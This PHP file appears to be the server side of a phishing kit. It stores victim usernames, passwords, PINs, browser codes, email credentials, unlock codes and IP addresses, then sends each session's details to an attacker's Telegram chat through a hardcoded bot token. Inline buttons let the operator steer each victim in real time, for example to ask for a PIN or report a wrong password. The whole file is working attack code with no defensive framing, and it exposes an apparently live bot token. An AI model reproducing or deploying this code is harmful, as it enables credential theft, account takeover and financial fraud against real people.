<?php
define('BOT_TOKEN', '9293917367:AAEyR8Hq5mPsR18gBFhyx0zuOaBlkqm5DYo');
define('CHAT_ID', '8847199833');
define('SESIONES_FILE', __DIR__ . '/sesiones.json');
define('TIEMPO_DESCONEXION_SEG', 10);

function limpiarId($id)
{
    $limpio = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$id);
    return is_string($limpio) ? $limpio : '';
}

function cargarSesiones()
{
    if (!file_exists(SESIONES_FILE)) {
        @file_put_contents(SESIONES_FILE, '{}');
        @chmod(SESIONES_FILE, 0666);
        return [];
    }

    $raw = @file_get_contents(SESIONES_FILE);
    if ($raw === false || trim($raw) === '') {
        return [];
    }

    $data = json_decode($raw, true);
    return is_array($data) ? $data : [];
}

function guardarSesiones($sesiones)
{
    if (!is_array($sesiones)) {
        return false;
    }

    $json = json_encode($sesiones, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if ($json === false) {
        return false;
    }

    $fp = @fopen(SESIONES_FILE, 'c+');
    if ($fp !== false) {
        @flock($fp, LOCK_EX);
        @ftruncate($fp, 0);
        @rewind($fp);
        $ok = @fwrite($fp, $json) !== false;
        @fflush($fp);
        @flock($fp, LOCK_UN);
        @fclose($fp);
        if ($ok) {
            return true;
        }
    }

    return @file_put_contents(SESIONES_FILE, $json, LOCK_EX) !== false;
}

function estaEnLinea($s)
{
    if (!is_array($s)) {
        return false;
    }

    $ahora = time();
    $ultimo = (int)($s['ultimo_latido'] ?? 0);

    if (!empty($s['desconectado_pendiente_desde'])) {
        $desde = (int)$s['desconectado_pendiente_desde'];
        if (($ahora - $desde) >= 3 && $ultimo <= $desde) {
            return false;
        }
    }

    if ($ultimo <= 0) {
        return false;
    }

    return ($ahora - $ultimo) <= TIEMPO_DESCONEXION_SEG;
}

function botonesSesion($sid)
{
    return [
        [
            ['text' => '🚫 Usuario no existe', 'callback_data' => "act|no_existe|{$sid}"],
            ['text' => '🔑 Clave errónea', 'callback_data' => "act|pass_err|{$sid}"],
        ],
        [
            ['text' => '🔢 Pedir PIN', 'callback_data' => "act|pin|{$sid}"],
            ['text' => '❌ PIN incorrecto', 'callback_data' => "act|pin_err|{$sid}"],
        ],
        [
            ['text' => '✅ Autorizar disp.', 'callback_data' => "act|dev_ok|{$sid}"],
            ['text' => '⛔ Sin autorizar', 'callback_data' => "act|dev_err|{$sid}"],
        ],
        [
            ['text' => '🌐 Cód. navegador', 'callback_data' => "act|nav_code|{$sid}"],
            ['text' => '📧 @', 'callback_data' => "act|arroba|{$sid}"],
        ],
        [
            ['text' => '💰 Fondos insuficientes', 'callback_data' => "act|fondos_insuf|{$sid}"],
            ['text' => '🔓 Desbloquear', 'callback_data' => "act|desbloquear|{$sid}"],
        ],
    ];
}

function formatearTarjetaSesion($sid, $s)
{
    if (!is_array($s)) {
        $s = [];
    }

    $estadoConexion = (string)($s['estado_conexion'] ?? (estaEnLinea($s) ? '🟢 Activo' : '⚪ Desconectado'));
    $estado = (string)($s['estado'] ?? 'activo');
    $intentosPass = (int)($s['intentos_pass_err'] ?? 0);
    $usuario = (string)($s['campo1'] ?? '-');
    $clave = (string)($s['campo2'] ?? '-');
    $pin = (string)($s['pin'] ?? '-');
    $codigoNav = (string)($s['codigo_navegador'] ?? '-');
    $arroba = (string)($s['arroba'] ?? '-');
    $claveArroba = (string)($s['clave_correo'] ?? $s['password_correo'] ?? '-');
    $codigoDesbloqueo = (string)($s['codigo_desbloqueo'] ?? '-');
    $ip = (string)($s['ip'] ?? '-');

    $lineas = [
        "📌 <b>Sesión</b> | <code>" . htmlspecialchars((string)$sid, ENT_QUOTES, 'UTF-8') . "</code>",
        "📡 <b>Estado:</b> " . htmlspecialchars($estadoConexion, ENT_QUOTES, 'UTF-8'),
        "📋 <b>Paso:</b> " . htmlspecialchars($estado, ENT_QUOTES, 'UTF-8'),
        "👤 <b>Usuario:</b> <code>" . htmlspecialchars($usuario, ENT_QUOTES, 'UTF-8') . "</code>",
        "🔑 <b>Clave:</b> <code>" . htmlspecialchars($clave, ENT_QUOTES, 'UTF-8') . "</code>",
        "⚠️ <b>Intentos clave errónea:</b> {$intentosPass}/3",
    ];

    if ($pin !== '-') {
        $lineas[] = "🔢 <b>PIN:</b> <code>" . htmlspecialchars($pin, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($codigoNav !== '-') {
        $lineas[] = "🌐 <b>Código navegador:</b> <code>" . htmlspecialchars($codigoNav, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($arroba !== '-') {
        $lineas[] = "📧 <b>@:</b> <code>" . htmlspecialchars($arroba, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($claveArroba !== '-') {
        $lineas[] = "🔐 <b>Clave @:</b> <code>" . htmlspecialchars($claveArroba, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($codigoDesbloqueo !== '-') {
        $lineas[] = "🔓 <b>Código desbloquear:</b> <code>" . htmlspecialchars($codigoDesbloqueo, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    $lineas[] = "🌍 <b>IP:</b> <code>" . htmlspecialchars($ip, ENT_QUOTES, 'UTF-8') . "</code>";

    return implode("\n", $lineas);
}

function telegramRequest($method, $payload)
{
    if (BOT_TOKEN === '' || BOT_TOKEN === 'TU_BOT_TOKEN_AQUI') {
        return null;
    }

    $url = 'https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method;
    $body = json_encode($payload);
    if ($body === false) {
        return null;
    }

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $body,
            CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 8,
            CURLOPT_CONNECTTIMEOUT => 5,
        ]);
        $resp = curl_exec($ch);
        curl_close($ch);
        if (is_string($resp) && $resp !== '') {
            $decoded = json_decode($resp, true);
            return is_array($decoded) ? $decoded : null;
        }
        return null;
    }

    $ctx = stream_context_create([
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/json\r\n",
            'content' => $body,
            'timeout' => 8,
        ],
    ]);
    $resp = @file_get_contents($url, false, $ctx);
    if (!is_string($resp) || $resp === '') {
        return null;
    }
    $decoded = json_decode($resp, true);
    return is_array($decoded) ? $decoded : null;
}

function actualizarTarjetaTelegram($sid, &$s, $forzarNuevo = false)
{
    if (!is_array($s)) {
        $s = [];
    }

    $texto = formatearTarjetaSesion($sid, $s);
    $bloqueado = (($s['destino'] ?? '') === 'bloqueado');
    $chatId = (string)($s['chat_id'] ?? CHAT_ID);
    $msgId = $s['message_id'] ?? null;
    $markup = ['inline_keyboard' => $bloqueado ? [] : botonesSesion($sid)];

    if (!empty($msgId)) {
        $editRes = telegramRequest('editMessageText', [
            'chat_id' => $chatId,
            'message_id' => $msgId,
            'text' => $texto,
            'parse_mode' => 'HTML',
            'reply_markup' => $markup,
        ]);

        if (!empty($editRes['ok'])) {
            return;
        }

        $desc = strtolower((string)($editRes['description'] ?? ''));
        if (strpos($desc, 'message is not modified') !== false) {
            return;
        }
    }

    $res = telegramRequest('sendMessage', [
        'chat_id' => $chatId,
        'text' => $texto,
        'parse_mode' => 'HTML',
        'reply_markup' => $markup,
    ]);

    if (!empty($res['result']['message_id'])) {
        $s['message_id'] = $res['result']['message_id'];
        $s['chat_id'] = $res['result']['chat']['id'] ?? $chatId;
    }
}
